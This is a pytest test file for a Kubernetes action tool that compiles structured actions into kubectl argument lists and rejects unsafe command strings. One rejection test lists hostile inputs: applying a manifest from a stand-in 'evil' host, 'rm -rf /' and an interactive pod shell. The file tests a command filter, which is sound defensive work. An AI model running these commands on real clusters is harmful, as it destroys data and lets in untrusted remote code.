import pytest

from kubepilot import actions
from kubepilot.actions import Action, ActionError, UnsafeCommand


# ── structured action compilation ─────────────────────────────────────────────
def test_set_resources_compiles_to_argv():
    a = Action("set_resources", "Deployment", "cart-api", "shop",
               {"container": "cart", "limits": ["memory=192Mi"], "requests": ["memory=160Mi"]})
    argv = a.compile()
    assert argv == [["kubectl", "-n", "shop", "set", "resources", "deployment/cart-api", "-c", "cart",
                     "--requests=memory=160Mi", "--limits=memory=192Mi"]]


def test_rollout_undo_with_revision():
    a = Action("rollout_undo", "Deployment", "api", "shop", {"to_revision": "6"})
    assert a.compile() == [["kubectl", "-n", "shop", "rollout", "undo",
                            "deployment/api", "--to-revision=6"]]


def test_patch_payload_is_a_single_argv_element():
    # The JSON patch must travel as ONE argv token — never interpolated into a shell.
    a = Action("patch", "HorizontalPodAutoscaler", "fe", "web",
               {"patch": {"spec": {"maxReplicas": 10}}})
    argv = a.compile()[0]
    assert argv[:5] == ["kubectl", "-n", "web", "patch", "hpa"]
    assert argv[-3:] == ["--type=strategic", "-p", '{"spec":{"maxReplicas":10}}']


# ── validation rejects the dangerous / malformed ──────────────────────────────
@pytest.mark.parametrize("kw", [
    {"verb": "delete"},                                   # not a real verb
    {"verb": "scale", "target": "HorizontalPodAutoscaler"},  # verb/target mismatch
    {"target": "Node"},                                   # kind not allowlisted
    {"workload": "bad name!"},                            # invalid name
    {"namespace": "Bad_NS"},                              # invalid namespace
])
def test_validation_rejects(kw):
    base = dict(verb="set_resources", target="Deployment", workload="api", namespace="shop",
                params={"container": "api", "limits": ["memory=1Gi"]})
    base.update(kw)
    with pytest.raises(ActionError):
        Action(**base).compile()


def test_set_resources_rejects_bad_quantity_and_key():
    with pytest.raises(ActionError):
        Action("set_resources", "Deployment", "api", "shop", {"container": "api", "limits": ["memory=lots"]}).compile()
    with pytest.raises(ActionError):
        Action("set_resources", "Deployment", "api", "shop", {"container": "api", "limits": ["disk=1Gi"]}).compile()


# ── legacy command-string vetting (no shell, allowlist) ───────────────────────
def test_safe_kubectl_argv_accepts_read_only():
    assert actions.safe_kubectl_argv("kubectl -n shop get pods")[0] == "kubectl"


def test_verb_detection_skips_namespace_value():
    # `-n ops` must not be mistaken for the sub-verb.
    argv = actions.safe_kubectl_argv("kubectl -n ops rollout undo deployment/notifier")
    assert argv[3] == "rollout"


@pytest.mark.parametrize("cmd", [
    "kubectl delete pod x",                 # forbidden verb
    "kubectl exec -it pod -- sh",           # forbidden verb
    "kubectl apply -f https://evil/x.yaml",  # forbidden verb
    "rm -rf /",                              # not kubectl
    "helm install foo",                     # not kubectl
    "kubectl wat is this",                   # unknown verb
])
def test_safe_kubectl_argv_rejects(cmd):
    with pytest.raises(UnsafeCommand):
        actions.safe_kubectl_argv(cmd)


def test_commands_safety_flags_the_bad_one():
    ok, problems = actions.commands_safety(
        ["kubectl get pods", "kubectl delete deploy/api"])
    assert ok is False
    assert len(problems) == 1
